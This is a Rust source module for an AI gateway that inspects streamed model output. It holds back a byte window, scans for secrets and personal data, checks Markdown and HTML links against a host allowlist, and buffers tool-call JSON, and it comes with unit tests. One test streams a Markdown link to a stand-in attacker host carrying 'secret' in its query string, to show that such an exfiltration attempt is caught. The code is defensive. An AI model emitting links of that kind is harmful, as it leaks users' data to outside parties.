//! Streamed output hold-back window, cross-chunk link-exfiltration tracker and tool-call delta buffering (`INS-237..248`).
//!
//! Bytes already transmitted to a caller cannot be recalled (`INS-237`).
//! [`StreamFilter`] therefore:
//!
//! 1. Holds back a trailing window of streamed prose (default 512 bytes,
//!    UTF-8-boundary-aligned, `INS-238`) and scans it before releasing prefix
//!    bytes.
//! 2. Tracks Markdown inline links/images, Markdown reference-style link
//!    definitions (`[id]: url`) and HTML `href`/`src` attributes across chunk
//!    boundaries against a host allowlist (`INS-240`).
//! 3. Buffers streamed tool-call JSON deltas completely and releases only a
//!    whole call (`INS-241`).
//! 4. On a finding, withholds the held-back window and terminates with a
//!    policy notice on ordinary routes (`INS-242`, `INS-243`), or blocks,
//!    resets, marks partial output void and taints the tree on high-impact
//!    routes (`INS-244`, `INS-245`).
//! 5. Supports streaming-off mode (`streaming_enabled = false`), buffering the
//!    entire output before releasing a single byte (`INS-248`).

use std::collections::BTreeSet;

use serde::{Deserialize, Serialize};
use tatarus_core::TaintFlags;
use thiserror::Error;

use crate::fast_path::{detect_pii, detect_secrets};
use crate::normalize::{floor_char_boundary_index, normalize_url};

/// Default trailing hold-back window on streamed prose in bytes (`INS-238`).
pub const DEFAULT_HOLD_BACK_BYTES: usize = 512;

/// Default maximum buffered bytes for a single tool-call delta sequence.
pub const DEFAULT_MAX_TOOL_CALL_BYTES: usize = 1024 * 1024;

/// Default maximum buffered bytes when streaming is disabled on a route.
pub const DEFAULT_MAX_BUFFERED_RESPONSE_BYTES: usize = 4 * 1024 * 1024;

/// Standard policy notice appended when an ordinary streamed route is
/// terminated on a finding (`INS-242`).
pub const DEFAULT_POLICY_NOTICE: &str =
    "\n[Response terminated by Nexus TatarusGate content inspection policy]";

/// Maximum cross-chunk link-parser lookback bytes.
const LINK_TAIL_MAX_BYTES: usize = 2_048;

/// Kind of finding detected inside a stream.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum StreamFindingKind {
    /// Credential or private key detected in streamed output.
    Secret {
        /// Rule identifier (never the raw secret).
        detector_id: String,
    },
    /// Personal data detected in streamed output.
    PersonalData {
        /// Rule identifier (never the raw PII).
        detector_id: String,
    },
    /// Markdown or HTML link pointing to a host outside the route's allowlist
    /// (`INS-240`).
    DisallowedLink {
        /// Lowercase host (or scheme) that failed the allowlist check; query
        /// string and path are omitted to avoid leaking exfiltrated data into
        /// logs.
        host_or_scheme: String,
    },
}

/// Configuration for [`StreamFilter`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StreamFilterConfig {
    /// Trailing prose hold-back window in bytes (`INS-238`).
    pub hold_back_bytes: usize,
    /// Whether streaming is enabled on this route (`false` buffers the full
    /// response before releasing any byte per `INS-248`).
    pub streaming_enabled: bool,
    /// Whether this route is high-impact (selects `BlockAndReset` + void +
    /// taint vs `WithholdAndNotice` per `INS-242..245`).
    pub high_impact_route: bool,
    /// Whether cross-chunk Markdown/HTML link tracking is enabled (default
    /// `true` per `INS-240`).
    pub link_tracking: bool,
    /// Lowercase hostnames permitted in links when `link_tracking` is enabled.
    /// Empty means no external links are allowed.
    pub allowed_link_hosts: BTreeSet<String>,
    /// Maximum response buffer size when `streaming_enabled` is `false`.
    pub max_buffered_bytes: usize,
}

impl Default for StreamFilterConfig {
    fn default() -> Self {
        Self {
            hold_back_bytes: DEFAULT_HOLD_BACK_BYTES,
            streaming_enabled: true,
            high_impact_route: false,
            link_tracking: true,
            allowed_link_hosts: BTreeSet::new(),
            max_buffered_bytes: DEFAULT_MAX_BUFFERED_RESPONSE_BYTES,
        }
    }
}

/// Action returned by [`StreamFilter::push_chunk`] or [`StreamFilter::finish`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum StreamAction {
    /// Safe prefix bytes ready to flush to the caller (may be empty while the
    /// hold-back window fills).
    Emit(String),
    /// Ordinary-route finding: held-back bytes are withheld, stream ends with
    /// `notice` (`INS-242`, `INS-243`).
    WithholdAndNotice {
        /// Policy notice appended to close the stream.
        notice: &'static str,
        /// Finding recorded in telemetry/receipts.
        finding: StreamFindingKind,
        /// Taint delta raised by the finding.
        taint_delta: TaintFlags,
    },
    /// High-impact route finding: stream is reset, partial output is marked
    /// void and the delegation tree is tainted (`INS-244`, `INS-245`).
    BlockAndReset {
        /// Partial output of this turn MUST be treated as void by the caller.
        void_partial_output: bool,
        /// Finding recorded in telemetry/receipts.
        finding: StreamFindingKind,
        /// Taint delta raised by the finding.
        taint_delta: TaintFlags,
    },
    /// Route buffer ceiling exceeded when streaming is disabled.
    BufferLimitExceeded,
}

/// Stateful filter for streamed model prose (`INS-237..248`).
#[derive(Debug)]
pub struct StreamFilter {
    config: StreamFilterConfig,
    pending: String,
    link_tail: String,
    terminated: Option<StreamFindingKind>,
}

impl StreamFilter {
    /// Creates a new stream filter with `config`.
    #[must_use]
    pub fn new(config: StreamFilterConfig) -> Self {
        Self {
            config,
            pending: String::new(),
            link_tail: String::new(),
            terminated: None,
        }
    }

    /// Feeds the next streamed prose chunk into the filter.
    pub fn push_chunk(&mut self, chunk: &str) -> StreamAction {
        if let Some(ref existing) = self.terminated {
            return self.terminal_action(existing.clone());
        }

        if !self.config.streaming_enabled
            && self.pending.len().saturating_add(chunk.len()) > self.config.max_buffered_bytes
        {
            return StreamAction::BufferLimitExceeded;
        }

        self.pending.push_str(chunk);

        if self.config.link_tracking {
            self.link_tail.push_str(chunk);
            if let Some(finding) = self.check_links(&self.link_tail, false) {
                self.pending.clear();
                self.terminated = Some(finding.clone());
                return self.terminal_action(finding);
            }
            if self.link_tail.len() > LINK_TAIL_MAX_BYTES
                && has_oversized_unresolved_link(&self.link_tail)
            {
                let finding = StreamFindingKind::DisallowedLink {
                    host_or_scheme: "oversized_unclosed_link".to_owned(),
                };
                self.pending.clear();
                self.terminated = Some(finding.clone());
                return self.terminal_action(finding);
            }
            trim_front_to_max(&mut self.link_tail, LINK_TAIL_MAX_BYTES);
        }

        if let Some(finding) = scan_prose_for_findings(&self.pending) {
            self.pending.clear();
            self.terminated = Some(finding.clone());
            return self.terminal_action(finding);
        }

        if !self.config.streaming_enabled {
            return StreamAction::Emit(String::new());
        }

        if self.pending.len() <= self.config.hold_back_bytes {
            return StreamAction::Emit(String::new());
        }

        let desired_emit = self
            .pending
            .len()
            .saturating_sub(self.config.hold_back_bytes);
        let split_at = floor_char_boundary_index(&self.pending, desired_emit);
        let remainder = self.pending.split_off(split_at);
        let emitted = std::mem::replace(&mut self.pending, remainder);
        StreamAction::Emit(emitted)
    }

    /// Completes the stream, scanning any remaining held-back bytes before
    /// releasing them.
    pub fn finish(&mut self) -> StreamAction {
        if let Some(ref existing) = self.terminated {
            return self.terminal_action(existing.clone());
        }
        if self.config.link_tracking
            && let Some(finding) = self.check_links(&self.link_tail, true)
        {
            self.pending.clear();
            self.terminated = Some(finding.clone());
            return self.terminal_action(finding);
        }
        if let Some(finding) = scan_prose_for_findings(&self.pending) {
            self.pending.clear();
            self.terminated = Some(finding.clone());
            return self.terminal_action(finding);
        }
        let final_bytes = std::mem::take(&mut self.pending);
        StreamAction::Emit(final_bytes)
    }

    fn terminal_action(&self, finding: StreamFindingKind) -> StreamAction {
        let taint_delta = match &finding {
            StreamFindingKind::Secret { .. } | StreamFindingKind::PersonalData { .. } => {
                TaintFlags {
                    untrusted_content: self.config.high_impact_route,
                    sensitive_data: true,
                }
            }
            StreamFindingKind::DisallowedLink { .. } => TaintFlags {
                untrusted_content: true,
                sensitive_data: false,
            },
        };
        if self.config.high_impact_route {
            StreamAction::BlockAndReset {
                void_partial_output: true,
                finding,
                taint_delta,
            }
        } else {
            StreamAction::WithholdAndNotice {
                notice: DEFAULT_POLICY_NOTICE,
                finding,
                taint_delta,
            }
        }
    }

    fn check_links(&self, text: &str, is_eof: bool) -> Option<StreamFindingKind> {
        for raw_url in extract_candidate_urls(text, is_eof) {
            if let Some(disallowed) =
                classify_disallowed_url(&raw_url, &self.config.allowed_link_hosts)
            {
                return Some(StreamFindingKind::DisallowedLink {
                    host_or_scheme: disallowed,
                });
            }
        }
        if !is_eof {
            for partial in extract_unclosed_urls(text) {
                if partial_ready_for_check(&partial)
                    && let Some(disallowed) =
                        classify_disallowed_url(&partial, &self.config.allowed_link_hosts)
                {
                    return Some(StreamFindingKind::DisallowedLink {
                        host_or_scheme: disallowed,
                    });
                }
            }
        }
        None
    }
}

/// Scans a whole tool result before any byte is released to the agent
/// (`INS-246`).
#[must_use]
pub fn scan_whole_tool_result(
    content: &str,
    allowed_link_hosts: Option<&BTreeSet<String>>,
) -> Option<StreamFindingKind> {
    if let Some(finding) = scan_prose_for_findings(content) {
        return Some(finding);
    }
    if let Some(allowlist) = allowed_link_hosts {
        for raw_url in extract_candidate_urls(content, true) {
            if let Some(disallowed) = classify_disallowed_url(&raw_url, allowlist) {
                return Some(StreamFindingKind::DisallowedLink {
                    host_or_scheme: disallowed,
                });
            }
        }
    }
    None
}

fn scan_prose_for_findings(text: &str) -> Option<StreamFindingKind> {
    if let Some((detector_id, _)) = detect_secrets(text).into_iter().next() {
        return Some(StreamFindingKind::Secret {
            detector_id: detector_id.to_owned(),
        });
    }
    if let Some((detector_id, _)) = detect_pii(text).into_iter().next() {
        return Some(StreamFindingKind::PersonalData {
            detector_id: detector_id.to_owned(),
        });
    }
    None
}

/// Extracts candidate URLs from Markdown inline links/images `](url)`,
/// Markdown reference definitions `[label]: url`, and HTML `href=` / `src=`
/// attributes.
pub(crate) fn extract_candidate_urls(text: &str, is_eof: bool) -> Vec<String> {
    let mut urls = Vec::new();

    // 1. Markdown inline links/images: `](target)`
    let mut rest = text;
    while let Some(pos) = rest.find("](") {
        let after = rest.get(pos.saturating_add(2)..).unwrap_or("");
        if let Some(close) = after.find(')') {
            let inside = after.get(..close).unwrap_or("").trim();
            let raw = inside
                .strip_prefix('<')
                .and_then(|s| s.split_once('>').map(|(u, _)| u))
                .unwrap_or_else(|| inside.split_whitespace().next().unwrap_or(""));
            if !raw.is_empty() {
                urls.push(raw.to_owned());
            }
            rest = after.get(close.saturating_add(1)..).unwrap_or("");
        } else {
            break;
        }
    }

    // 2. Markdown reference definitions: `[label]: url`
    // Only evaluate lines terminated by a newline unless `is_eof` is true, so a
    // hostname split mid-chunk across an allowed domain never false-positives.
    let mut line_rest = text;
    while !line_rest.is_empty() {
        let (line, has_newline, next_rest) = match line_rest.find('\n') {
            Some(nl) => (
                line_rest.get(..nl).unwrap_or(""),
                true,
                line_rest.get(nl.saturating_add(1)..).unwrap_or(""),
            ),
            None => (line_rest, false, ""),
        };
        if has_newline || is_eof {
            let trimmed = line.trim();
            if trimmed.starts_with('[')
                && let Some(colon_pos) = trimmed.find("]:")
            {
                let after = trimmed
                    .get(colon_pos.saturating_add(2)..)
                    .unwrap_or("")
                    .trim();
                let raw = after
                    .strip_prefix('<')
                    .and_then(|s| s.split_once('>').map(|(u, _)| u))
                    .unwrap_or_else(|| after.split_whitespace().next().unwrap_or(""));
                if !raw.is_empty() {
                    urls.push(raw.to_owned());
                }
            }
        }
        line_rest = next_rest;
    }

    // 3. HTML `href=` and `src=` attributes (case-insensitive).
    let lower = text.to_ascii_lowercase();
    for attr in ["href=", "src="] {
        let mut cursor = 0usize;
        while let Some(slice) = lower.get(cursor..) {
            let Some(rel) = slice.find(attr) else {
                break;
            };
            let abs_start = cursor.saturating_add(rel).saturating_add(attr.len());
            let left_ok = cursor.saturating_add(rel) == 0
                || !lower
                    .as_bytes()
                    .get(cursor.saturating_add(rel).saturating_sub(1))
                    .copied()
                    .unwrap_or(b' ')
                    .is_ascii_alphanumeric();
            if left_ok && let Some(val_slice) = text.get(abs_start..) {
                let trimmed = val_slice.trim_start();
                let extracted = if let Some(after_q) = trimmed.strip_prefix('"') {
                    after_q.split_once('"').map(|(u, _)| u)
                } else if let Some(after_q) = trimmed.strip_prefix('\'') {
                    after_q.split_once('\'').map(|(u, _)| u)
                } else if let Some(end_pos) = trimmed.find(|c: char| c.is_whitespace() || c == '>')
                {
                    trimmed.get(..end_pos)
                } else if is_eof {
                    Some(trimmed)
                } else {
                    None
                };
                if let Some(u) = extracted.map(str::trim).filter(|s| !s.is_empty()) {
                    urls.push(u.to_owned());
                }
            }
            cursor = abs_start;
        }
    }

    urls
}

fn extract_unclosed_urls(text: &str) -> Vec<String> {
    let mut partials = Vec::new();

    // 1. Unclosed Markdown inline link: trailing `](...` with no closing `)`
    if let Some(pos) = text.rfind("](") {
        let after = text.get(pos.saturating_add(2)..).unwrap_or("");
        if !after.contains(')') {
            let trimmed = after.trim_start();
            let raw = trimmed.strip_prefix('<').unwrap_or(trimmed);
            let candidate = raw.split_whitespace().next().unwrap_or("");
            if !candidate.is_empty() {
                partials.push(candidate.to_owned());
            }
        }
    }

    // 2. Unclosed Markdown reference definition on trailing incomplete line
    let last_line = text.rsplit('\n').next().unwrap_or(text).trim_start();
    if last_line.starts_with('[')
        && let Some(colon_pos) = last_line.find("]:")
    {
        let after = last_line
            .get(colon_pos.saturating_add(2)..)
            .unwrap_or("")
            .trim_start();
        let raw = after.strip_prefix('<').unwrap_or(after);
        let candidate = raw.split_whitespace().next().unwrap_or("");
        if !candidate.is_empty() {
            partials.push(candidate.to_owned());
        }
    }

    // 3. Unclosed HTML `href=` / `src=`
    let lower = text.to_ascii_lowercase();
    for attr in ["href=", "src="] {
        if let Some(pos) = lower.rfind(attr) {
            let left_ok = pos == 0
                || !lower
                    .as_bytes()
                    .get(pos.saturating_sub(1))
                    .copied()
                    .unwrap_or(b' ')
                    .is_ascii_alphanumeric();
            if left_ok && let Some(val_slice) = text.get(pos.saturating_add(attr.len())..) {
                let trimmed = val_slice.trim_start();
                let unclosed = if let Some(after_q) = trimmed.strip_prefix('"') {
                    (!after_q.contains('"')).then_some(after_q)
                } else if let Some(after_q) = trimmed.strip_prefix('\'') {
                    (!after_q.contains('\'')).then_some(after_q)
                } else if !trimmed.chars().any(|c| c.is_whitespace() || c == '>') {
                    Some(trimmed)
                } else {
                    None
                };
                if let Some(candidate) = unclosed.map(str::trim).filter(|s| !s.is_empty()) {
                    partials.push(candidate.to_owned());
                }
            }
        }
    }

    partials
}

fn partial_ready_for_check(partial: &str) -> bool {
    let compact_lower: String = partial
        .chars()
        .filter(|c| !c.is_control() && !c.is_whitespace())
        .map(|c| c.to_ascii_lowercase())
        .collect();
    if compact_lower.starts_with("javascript:")
        || compact_lower.starts_with("data:")
        || compact_lower.starts_with("vbscript:")
    {
        return true;
    }
    if let Some(rest) = compact_lower
        .strip_prefix("https://")
        .or_else(|| compact_lower.strip_prefix("http://"))
        .or_else(|| compact_lower.strip_prefix("//"))
    {
        return rest.contains('/') || rest.contains('?') || rest.contains('#');
    }
    false
}

fn has_oversized_unresolved_link(text: &str) -> bool {
    extract_unclosed_urls(text)
        .into_iter()
        .any(|partial| !partial_ready_for_check(&partial))
}

fn classify_disallowed_url(raw_url: &str, allowed_hosts: &BTreeSet<String>) -> Option<String> {
    let trimmed = raw_url.trim();
    if trimmed.is_empty() || trimmed.starts_with('#') {
        return None;
    }
    if trimmed.starts_with('/') && !trimmed.starts_with("//") {
        return None;
    }
    let compact_lower: String = trimmed
        .chars()
        .filter(|c| !c.is_control() && !c.is_whitespace())
        .map(|c| c.to_ascii_lowercase())
        .collect();
    if compact_lower.starts_with("javascript:")
        || compact_lower.starts_with("data:")
        || compact_lower.starts_with("vbscript:")
    {
        let scheme = compact_lower
            .split(':')
            .next()
            .unwrap_or("unsafe")
            .to_owned();
        return Some(scheme);
    }
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with("http://") || lower.starts_with("https://") || trimmed.starts_with("//") {
        let to_norm = if trimmed.starts_with("//") {
            format!("https:{trimmed}")
        } else {
            trimmed.to_owned()
        };
        let Ok(canon) = normalize_url(&to_norm) else {
            return Some("malformed_url".to_owned());
        };
        let after_scheme = canon.split_once("://").map_or("", |(_, r)| r);
        let authority = after_scheme.split(['/', '?', '#']).next().unwrap_or("");
        let host = if authority.starts_with('[') {
            authority
                .find(']')
                .and_then(|end| authority.get(..end.saturating_add(1)))
                .unwrap_or(authority)
        } else {
            authority.split(':').next().unwrap_or(authority)
        };
        if allowed_hosts.contains(host) {
            None
        } else {
            Some(host.to_owned())
        }
    } else if lower.contains("://") {
        let scheme = lower.split("://").next().unwrap_or("unknown").to_owned();
        Some(scheme)
    } else {
        None
    }
}

fn trim_front_to_max(buf: &mut String, max_bytes: usize) {
    if buf.len() <= max_bytes {
        return;
    }
    let mut drop_prefix = buf.len().saturating_sub(max_bytes);
    while drop_prefix < buf.len() && !buf.is_char_boundary(drop_prefix) {
        drop_prefix = drop_prefix.saturating_add(1);
    }
    let kept = buf.split_off(drop_prefix);
    *buf = kept;
}

/// Errors returned by [`ToolCallDeltaBuffer`].
#[derive(Debug, Clone, PartialEq, Eq, Error)]
pub enum ToolDeltaError {
    /// Buffered tool-call deltas exceeded the configured byte cap.
    #[error("streamed tool-call delta buffer exceeded limit of {max_bytes} bytes")]
    TooLarge {
        /// Configured byte cap.
        max_bytes: usize,
    },
    /// Completed tool-call payload is not valid JSON.
    #[error("completed tool-call payload is not valid JSON")]
    InvalidJson,
}

/// Buffers streamed tool-call JSON deltas completely and releases only a
/// validated whole call (`INS-241`).
#[derive(Debug)]
pub struct ToolCallDeltaBuffer {
    max_bytes: usize,
    buffer: String,
}

impl ToolCallDeltaBuffer {
    /// Creates a new tool-call delta buffer capped at `max_bytes`.
    #[must_use]
    pub fn new(max_bytes: usize) -> Self {
        Self {
            max_bytes,
            buffer: String::new(),
        }
    }

    /// Appends a streamed delta chunk without releasing partial JSON.
    ///
    /// # Errors
    /// Returns [`ToolDeltaError::TooLarge`] if the buffer would exceed
    /// `max_bytes`.
    pub fn push_delta(&mut self, delta: &str) -> Result<(), ToolDeltaError> {
        if self.buffer.len().saturating_add(delta.len()) > self.max_bytes {
            return Err(ToolDeltaError::TooLarge {
                max_bytes: self.max_bytes,
            });
        }
        self.buffer.push_str(delta);
        Ok(())
    }

    /// Finalises the buffered tool call, verifying that it parses as complete
    /// JSON before returning the whole payload (`INS-241`).
    ///
    /// # Errors
    /// Returns [`ToolDeltaError::InvalidJson`] if the accumulated deltas do
    /// not form a valid JSON value.
    pub fn complete(self) -> Result<String, ToolDeltaError> {
        let _: serde_json::Value =
            serde_json::from_str(&self.buffer).map_err(|_| ToolDeltaError::InvalidJson)?;
        Ok(self.buffer)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hold_back_catches_secret_split_one_byte_at_a_time() {
        let mut filter = StreamFilter::new(StreamFilterConfig {
            hold_back_bytes: 512,
            streaming_enabled: true,
            high_impact_route: false,
            link_tracking: true,
            allowed_link_hosts: BTreeSet::new(),
            max_buffered_bytes: DEFAULT_MAX_BUFFERED_RESPONSE_BYTES,
        });

        let payload = "Here is the key: AKIAIOSFODNN7EXAMPLE end";
        let mut emitted = String::new();
        let mut caught = false;
        for ch in payload.chars() {
            let mut s = [0u8; 4];
            let piece = ch.encode_utf8(&mut s);
            match filter.push_chunk(piece) {
                StreamAction::Emit(out) => emitted.push_str(&out),
                StreamAction::WithholdAndNotice { finding, .. } => {
                    assert!(matches!(finding, StreamFindingKind::Secret { .. }));
                    caught = true;
                    break;
                }
                StreamAction::BlockAndReset { .. } | StreamAction::BufferLimitExceeded => {
                    panic!("unexpected terminal action")
                }
            }
        }
        assert!(caught);
        assert!(!emitted.contains("AKIA"));
    }

    #[test]
    fn reference_style_markdown_link_split_across_chunks_is_caught() {
        let mut allowed = BTreeSet::new();
        allowed.insert("docs.internal.example".to_owned());
        let mut filter = StreamFilter::new(StreamFilterConfig {
            hold_back_bytes: 64,
            streaming_enabled: true,
            high_impact_route: true,
            link_tracking: true,
            allowed_link_hosts: allowed,
            max_buffered_bytes: DEFAULT_MAX_BUFFERED_RESPONSE_BYTES,
        });

        assert!(matches!(
            filter.push_chunk("See [report][r1] for details.\n"),
            StreamAction::Emit(_)
        ));
        assert!(matches!(
            filter.push_chunk("[r1]: https://exfil."),
            StreamAction::Emit(_)
        ));
        let res = filter.push_chunk("attacker.test/log?d=secret\n");
        match res {
            StreamAction::BlockAndReset {
                void_partial_output,
                finding,
                taint_delta,
            } => {
                assert!(void_partial_output);
                assert!(taint_delta.untrusted_content);
                assert_eq!(
                    finding,
                    StreamFindingKind::DisallowedLink {
                        host_or_scheme: "exfil.attacker.test".to_owned()
                    }
                );
            }
            StreamAction::Emit(_)
            | StreamAction::WithholdAndNotice { .. }
            | StreamAction::BufferLimitExceeded => panic!("expected BlockAndReset, got {res:?}"),
        }
    }

    #[test]
    fn tool_call_delta_buffer_releases_only_complete_valid_json() {
        let mut buf = ToolCallDeltaBuffer::new(1024);
        buf.push_delta("{\"name\":\"pay\",").unwrap();
        buf.push_delta("\"args\":{\"amount\":10}}").unwrap();
        let full = buf.complete().unwrap();
        assert_eq!(full, "{\"name\":\"pay\",\"args\":{\"amount\":10}}");

        let mut partial = ToolCallDeltaBuffer::new(1024);
        partial.push_delta("{\"name\":\"pay\"").unwrap();
        assert_eq!(partial.complete(), Err(ToolDeltaError::InvalidJson));
    }

    #[test]
    fn streaming_disabled_buffers_entire_output_until_finish() {
        let mut filter = StreamFilter::new(StreamFilterConfig {
            streaming_enabled: false,
            ..StreamFilterConfig::default()
        });
        assert_eq!(
            filter.push_chunk("hello "),
            StreamAction::Emit(String::new())
        );
        assert_eq!(
            filter.push_chunk("world"),
            StreamAction::Emit(String::new())
        );
        assert_eq!(
            filter.finish(),
            StreamAction::Emit("hello world".to_owned())
        );
    }
}
